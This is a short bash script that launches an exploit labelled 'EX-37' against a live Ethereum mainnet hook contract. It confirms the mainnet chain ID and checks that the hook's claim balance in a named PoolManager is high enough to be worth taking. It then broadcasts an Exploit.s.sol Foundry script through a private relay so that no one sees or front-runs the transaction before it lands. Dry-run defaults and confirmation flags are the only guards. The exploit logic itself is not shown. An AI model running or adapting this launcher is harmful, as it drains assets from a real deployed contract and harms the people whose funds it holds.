#!/usr/bin/env bash
# Private-mempool submission for EX-37. DEFAULTS TO DRY-RUN; requires CONFIRM_BROADCAST=YES.
# Recommended routes: Flashbots Protect REDACTED/fast or MEV Blocker https://rpc.mevblocker.io
set -euo pipefail
cd "$(dirname "$0")"
if [ "${1:-}" != "--send" ]; then
  echo "DRY-RUN default: running guarded dry-run (pass --send with CONFIRM_BROADCAST=YES to submit privately)"
  exec ./run.sh --dry-run
fi
RPC_URL="${RPC_URL:?export RPC_URL}"
PRIVATE_RPC_URL="${PRIVATE_RPC_URL:-REDACTED/fast}"
if [ "${CONFIRM_BROADCAST:-}" != "YES" ]; then echo "ABORT: set CONFIRM_BROADCAST=YES"; exit 1; fi
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "1" ]; then echo "ABORT: chain-id=$CHAIN_ID expected 1"; exit 1; fi
HOOK="0xe4544f99e39B0d120366814F9C84a6BeAb2350CC"
PM="0x000000000004444c5dc75cB358380D2e3dE08A90"
CLAIMS="$(cast call "$PM" "balanceOf(address,uint256)(uint256)" "$HOOK" 0 --block latest --rpc-url "$RPC_URL" | awk '{print $1}')"
if [ "$CLAIMS" -le 1000000000000 ]; then echo "ABORT: claims too low ($CLAIMS)"; exit 1; fi
if [ -n "${SIGNED_TX_FILE:-}" ]; then
  echo "== publish signed raw tx via configured private RPC endpoint =="
  cast publish --rpc-url "$PRIVATE_RPC_URL" "$(cat "$SIGNED_TX_FILE")"
else
  : "${PRIVATE_KEY:?export PRIVATE_KEY (or set SIGNED_TX_FILE with a locally signed raw tx)}"
  echo "== private submit via configured private RPC endpoint (Flashbots Protect / MEV Blocker) =="
  forge script script/Exploit.s.sol:ExploitScript \
    --rpc-url "$PRIVATE_RPC_URL" --broadcast --private-key "$PRIVATE_KEY" -vv
fi
